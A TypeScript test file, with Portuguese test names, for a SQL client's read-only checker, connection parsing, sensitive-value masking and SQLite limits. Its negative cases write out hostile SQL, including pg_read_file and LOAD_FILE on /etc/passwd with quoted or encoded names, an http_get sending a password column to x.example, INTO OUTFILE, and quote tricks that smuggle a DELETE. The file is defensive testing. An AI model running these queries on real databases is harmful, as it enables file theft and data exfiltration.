import { describe, expect, it } from 'vitest'
import {
  cannotPreview,
  databaseLabel,
  isSqlitePath,
  sqliteForbidden,
  transportProblem,
  isCnpj,
  isCpf,
  DEFAULT_MASKS,
  maskSensitiveValues,
  scrubSql,
  withoutWhere,
  canWrapWithLimit,
  checkSql,
  lexSql,
  maskResult,
  normalizeConnection,
  parseConnectionUrl,
  toCsv,
  type SqlResult,
} from './sql'

const read = (sql: string) => checkSql(sql).readOnly

describe('o que é só leitura', () => {
  it('aceita leituras comuns', () => {
    for (const sql of [
      'SELECT * FROM envelopes',
      '  select e.status, count(*) from envelopes e group by 1 order by 2 desc;',
      'WITH x AS (SELECT 1) SELECT * FROM x',
      'SHOW TABLES',
      'SHOW CREATE TABLE envelopes',
      'DESCRIBE envelopes',
      'EXPLAIN SELECT * FROM envelopes',
      "SELECT 'DROP TABLE envelopes; DELETE FROM x' AS texto",
      "SELECT REPLACE(name, 'a', 'b') FROM t",
      'SELECT `update`, "delete" FROM t -- DELETE FROM t\n',
      'SELECT updated_at, owner_id FROM t /* UPDATE t SET x = 1 */',
      'SELECT $$ DROP TABLE x $$',
      '(SELECT 1) UNION (SELECT 2)',
    ])
      expect(read(sql), sql).toBe(true)
  })

  it('recusa escrita, DDL e truques', () => {
    const cases: Array<[string, RegExp]> = [
      ['DELETE FROM envelopes', /DELETE/],
      ['UPDATE envelopes SET status = 1', /UPDATE/],
      ['DROP TABLE envelopes', /DROP/],
      ['SELECT 1; DROP TABLE envelopes', /DROP/],
      ['WITH d AS (DELETE FROM t RETURNING *) SELECT * FROM d', /DELETE/],
      ['SELECT * INTO copia FROM envelopes', /INTO/],
      ["SELECT * FROM t INTO OUTFILE '/tmp/x'", /INTO/],
      ['SELECT * FROM t FOR UPDATE', /UPDATE/],
      ['SELECT * FROM t LOCK IN SHARE MODE', /trava/],
      ['SELECT pg_terminate_backend(123)', /pg_terminate_backend/],
      ["SELECT LOAD_FILE('/etc/passwd')", /load_file/],
      ['SELECT /*!50000 1; DROP TABLE t */', /executável/],
      ['SET FOREIGN_KEY_CHECKS = 0', /SET/],
      ['USE outro_banco', /USE/],
      ['CALL limpar()', /CALL/],
      ['TRUNCATE envelopes', /TRUNCATE/],
      ['EXPLAIN ANALYZE DELETE FROM t', /DELETE/],
      ["SELECT nextval('seq')", /nextval/],
    ]
    for (const [sql, why] of cases) {
      const r = checkSql(sql)
      expect(r.readOnly, sql).toBe(false)
      expect(r.reason, sql).toMatch(why)
    }
  })

  it("aspas do PostgreSQL: barra invertida não escapa fora de E'…'", () => {
    expect(checkSql("SELECT 'a\\'; DELETE FROM t; --'", 'postgres').readOnly).toBe(false)
    expect(checkSql("SELECT E'a\\'; DELETE FROM t'", 'postgres').readOnly).toBe(true)
    expect(checkSql("SELECT 'a\\'; DELETE FROM t; --'", 'mysql').readOnly).toBe(true)
  })

  it('separa comandos respeitando aspas e comentários', () => {
    const l = lexSql("SELECT ';' AS a; -- fim; aqui\nSELECT 2;")
    expect(l.statements).toEqual(["SELECT ';' AS a", '-- fim; aqui\nSELECT 2'])
    expect(canWrapWithLimit('SELECT 1')).toBe(true)
    expect(canWrapWithLimit('-- x\nWITH a AS (SELECT 1) SELECT * FROM a')).toBe(true)
    expect(canWrapWithLimit('SHOW TABLES')).toBe(false)
    expect(checkSql('  ;  ')).toEqual({ statements: [], readOnly: true, reason: null })
  })
})

describe('conexões', () => {
  it('lê string de conexão', () => {
    expect(parseConnectionUrl('mysql://app:s%40nha@proxysql.local:6033/assinatura_digital')).toEqual({
      engine: 'mysql',
      host: 'proxysql.local',
      port: 6033,
      user: 'app',
      password: 's@nha',
      database: 'assinatura_digital',
      ssl: false,
    })
    expect(parseConnectionUrl('jdbc:postgresql://db.local/micro?sslmode=require')).toMatchObject({
      engine: 'postgres',
      port: 5432,
      database: 'micro',
      ssl: true,
      password: null,
    })
    expect(parseConnectionUrl('http://x')).toBeNull()
  })

  it('normaliza e aplica os padrões por ambiente', () => {
    const c = normalizeConnection({
      id: 'a',
      host: 'h',
      env: 'prod',
      engine: 'postgres',
      port: 'x',
      masks: ['*CPF*', '*cpf*'],
    })
    expect(c).toMatchObject({
      port: 5432,
      lockByDefault: true,
      agent: 'read',
      masks: ['*cpf*'],
      sslVerify: true,
    })
    expect(normalizeConnection({ id: 'a', host: '' })).toBeNull()
    expect(normalizeConnection({ id: 'b', host: 'h', env: 'dev' })?.lockByDefault).toBe(false)
  })
})

describe('resultado', () => {
  const result: SqlResult = {
    columns: [{ name: 'id' }, { name: 'cpf_signatario' }, { name: 'Email' }, { name: 'obs' }],
    rows: [
      [1, '123.456.789-00', 'a@b.c', 'x;"y"'],
      [2, null, 'd@e.f', null],
    ],
    rowCount: 2,
    truncated: false,
    affected: null,
    ms: 3,
    messages: [],
  }
  it('oculta as colunas pelo nome', () => {
    const { result: r, masked } = maskResult(result, ['*cpf*', '*email*'])
    expect(masked).toEqual(['cpf_signatario', 'Email'])
    expect(r.rows).toEqual([
      [1, '•••', '•••', 'x;"y"'],
      [2, null, '•••', null],
    ])
  })
  it('CSV com ponto e vírgula', () => {
    expect(toCsv(result).split('\r\n')[1]).toBe('1;123.456.789-00;a@b.c;"x;""y"""')
  })
})

describe('valores sensíveis em qualquer coluna', () => {
  const res = (rows: (string | number | null)[][]) => ({
    columns: rows[0].map((_, i) => ({ name: `c${i}` })),
    rows,
    rowCount: rows.length,
    truncated: false,
    affected: null,
    ms: 1,
    messages: [],
  })

  it('reconhece CPF e CNPJ pelos dígitos verificadores', () => {
    expect(isCpf('529.982.247-25')).toBe(true)
    expect(isCpf('52998224725')).toBe(true)
    expect(isCpf('52998224724')).toBe(false)
    expect(isCpf('11111111111')).toBe(false)
    expect(isCnpj('11.222.333/0001-81')).toBe(true)
    expect(isCnpj('11222333000180')).toBe(false)
  })

  it('troca só o trecho e deixa ids em paz', () => {
    const { result, count } = maskSensitiveValues(
      res([
        ['Cliente pediu: ligar 11 91234-5678 ou joao@empresa.com.br', '52998224725', '12345678901', 42],
        [
          'CPF 529.982.247-25 e CNPJ 11.222.333/0001-81',
          'id-52998224725',
          null,
          'uuid 0a77ec0c-9b44-baf5-264e',
        ],
      ]),
    )
    expect(result.rows[0]).toEqual(['Cliente pediu: ligar ••• ou •••', '•••', '12345678901', 42])
    expect(result.rows[1]).toEqual([
      'CPF ••• e CNPJ •••',
      'id-52998224725',
      null,
      'uuid 0a77ec0c-9b44-baf5-264e',
    ])
    expect(count).toBe(5)
  })

  it('não esconde UF, CEP, datas nem valores comuns', () => {
    const cols = ['uf', 'cep', 'cidade', 'criado_em', 'total', 'obs']
    const rows = [
      ['SP', '01310-100', 'São Paulo', '2025-04-29 01:14:00', '1234.56', 'entrega SP 2025-04-29'],
      ['MG', '30130-010', 'Belo Horizonte', '2024-12-01', '99', 'pedido 2024-0001-2345'],
    ]
    const r = { columns: cols.map((name) => ({ name, type: '' })), rows, rowCount: 2, ms: 0 } as never
    const byName = maskResult(r, DEFAULT_MASKS)
    expect(byName.masked).toEqual([])
    const { result, count } = maskSensitiveValues(byName.result)
    expect(count).toBe(0)
    expect(result.rows).toEqual(rows)
  })
})

describe('alterações', () => {
  it('sabe o que não dá para desfazer numa transação', () => {
    expect(cannotPreview('ALTER TABLE x ADD c int', 'mysql')).toBe(true)
    expect(cannotPreview('TRUNCATE x', 'mysql')).toBe(true)
    expect(cannotPreview('UPDATE x SET a = 1', 'mysql')).toBe(false)
    expect(cannotPreview('ALTER TABLE x ADD c int', 'postgres')).toBe(false)
    expect(cannotPreview('CREATE INDEX CONCURRENTLY i ON x (a)', 'postgres')).toBe(true)
    expect(cannotPreview('VACUUM x', 'postgres')).toBe(true)
  })

  it('avisa UPDATE e DELETE sem WHERE (palavra dentro de texto não conta)', () => {
    expect(withoutWhere('DELETE FROM x', 'mysql')).toBe(true)
    expect(withoutWhere("UPDATE x SET a = 'where'", 'postgres')).toBe(true)
    expect(withoutWhere('UPDATE x SET a = 1 WHERE id = 2', 'mysql')).toBe(false)
    expect(withoutWhere('INSERT INTO x VALUES (1)', 'mysql')).toBe(false)
  })

  it('tira senhas do SQL antes de guardar no histórico', () => {
    expect(scrubSql("CREATE USER 'a'@'%' IDENTIFIED BY 's3nh4!'")).toBe(
      "CREATE USER 'a'@'%' IDENTIFIED BY '•••'",
    )
    expect(scrubSql("ALTER ROLE app WITH PASSWORD 'xyz'")).toBe("ALTER ROLE app WITH PASSWORD '•••'")
    expect(scrubSql("SET PASSWORD = PASSWORD('abc')")).not.toContain('abc')
  })
})

describe('injeção pelo nome entre aspas e funções do servidor', () => {
  const ro = (sql: string, engine: 'mysql' | 'postgres' = 'postgres') => checkSql(sql, engine).readOnly
  it('função perigosa com o nome entre aspas ou com schema', () => {
    expect(ro(`SELECT "pg_read_file"('/etc/passwd')`)).toBe(false)
    expect(ro(`SELECT pg_catalog."pg_read_file" ('/etc/passwd')`)).toBe(false)
    expect(ro('SELECT `load_file`(0x2f6574632f706173737764)', 'mysql')).toBe(false)
    expect(ro('SELECT `SLEEP`(100)', 'mysql')).toBe(false)
    expect(ro(`SELECT U&"\\0070g_read_file"('/etc/passwd')`)).toBe(false)
  })
  it('rede e arquivos a partir do servidor', () => {
    expect(ro(`SELECT http_get('https://x.example/?d=' || senha) FROM usuarios`)).toBe(false)
    expect(ro(`SELECT net.http_post('https://x.example', '{}')`)).toBe(false)
    expect(ro(`SELECT * FROM dblink('host=x', 'select 1') AS t(a int)`)).toBe(false)
    expect(ro(`SELECT lo_import('/etc/passwd')`)).toBe(false)
    expect(ro(`SELECT pg_ls_logdir()`)).toBe(false)
    expect(ro(`SELECT query_to_xml('delete from x', true, true, '')`)).toBe(false)
    expect(ro(`SELECT 1 INTO OUTFILE '/tmp/x'`, 'mysql')).toBe(false)
  })
  it('nomes comuns continuam liberados', () => {
    expect(ro(`SELECT lower(nome), "http_status" FROM "pedidos" WHERE "sleep_hours" > 1`)).toBe(true)
    expect(ro('SELECT `status`, COUNT(*) FROM `envelopes` GROUP BY `status`', 'mysql')).toBe(true)
    expect(ro(`SELECT pg_sleep(0.1)`)).toBe(true)
  })
})

describe('SQLite', () => {
  it('arquivo: caminho completo com extensão de banco', () => {
    expect(isSqlitePath('C:\\Users\\ana\\Downloads\\loja.sqlite')).toBe(true)
    expect(isSqlitePath('/home/ana/loja.db')).toBe(true)
    expect(isSqlitePath('\\\\servidor\\dados\\loja.sqlite3')).toBe(true)
    expect(isSqlitePath('loja.db')).toBe(false)
    expect(isSqlitePath('C:\\Users\\ana\\.ssh\\id_rsa')).toBe(false)
    expect(isSqlitePath('/etc/passwd')).toBe(false)
  })

  it('conexão sem host, usuário, senha nem SSL, e sem exigir rede segura', () => {
    const c = normalizeConnection({
      id: 'a',
      engine: 'sqlite',
      database: '/dados/loja.sqlite',
      host: 'banco.empresa.com',
      user: 'root',
      ssl: true,
    })!
    expect(c).toMatchObject({
      engine: 'sqlite',
      host: '',
      user: '',
      port: 0,
      ssl: false,
      project: 'loja.sqlite',
    })
    expect(transportProblem(c)).toBeNull()
    expect(normalizeConnection({ id: 'b', engine: 'sqlite', database: 'relativo.db' })).toBeNull()
    expect(databaseLabel(c)).toBe('loja.sqlite')
  })

  it('nunca: outro arquivo, extensão ou transação própria', () => {
    expect(sqliteForbidden("ATTACH DATABASE '/tmp/x.db' AS x")).toMatch(/ATTACH/)
    expect(sqliteForbidden('detach x')).toMatch(/ATTACH/)
    expect(sqliteForbidden("VACUUM INTO '/tmp/copia.db'")).toMatch(/VACUUM INTO/)
    expect(sqliteForbidden("SELECT load_extension('/tmp/x.so')")).toMatch(/load_extension/)
    expect(sqliteForbidden('BEGIN; DELETE FROM t; COMMIT')).toMatch(/transações/)
    expect(sqliteForbidden('SELECT * FROM t; VACUUM')).toBeNull()
    expect(sqliteForbidden("UPDATE t SET nota = 'attach' WHERE id = 1")).toBeNull()
  })

  it('leitura no dialeto do SQLite', () => {
    // barra invertida não escapa: o texto termina na aspa e o DELETE aparece
    expect(checkSql("SELECT 'a\\' ; DELETE FROM t; --'", 'sqlite').readOnly).toBe(false)
    // [nome] é um nome: coluna chamada update não é UPDATE
    expect(checkSql('SELECT [update] FROM [pedidos]', 'sqlite').readOnly).toBe(true)
    expect(checkSql("SELECT * FROM pragma_table_info('t')", 'sqlite').readOnly).toBe(true)
    expect(checkSql('PRAGMA table_info(t)', 'sqlite').readOnly).toBe(false)
    expect(checkSql("ATTACH 'x.db' AS x", 'sqlite').readOnly).toBe(false)
    expect(checkSql("SELECT writefile('/tmp/x', 'a')", 'sqlite').readOnly).toBe(false)
  })

  it('prévia: estrutura também volta atrás; VACUUM e PRAGMA não', () => {
    expect(cannotPreview('CREATE TABLE t (a)', 'sqlite')).toBe(false)
    expect(cannotPreview('DROP TABLE t', 'sqlite')).toBe(false)
    expect(cannotPreview('VACUUM', 'sqlite')).toBe(true)
    expect(cannotPreview('PRAGMA user_version = 2', 'sqlite')).toBe(true)
  })
})
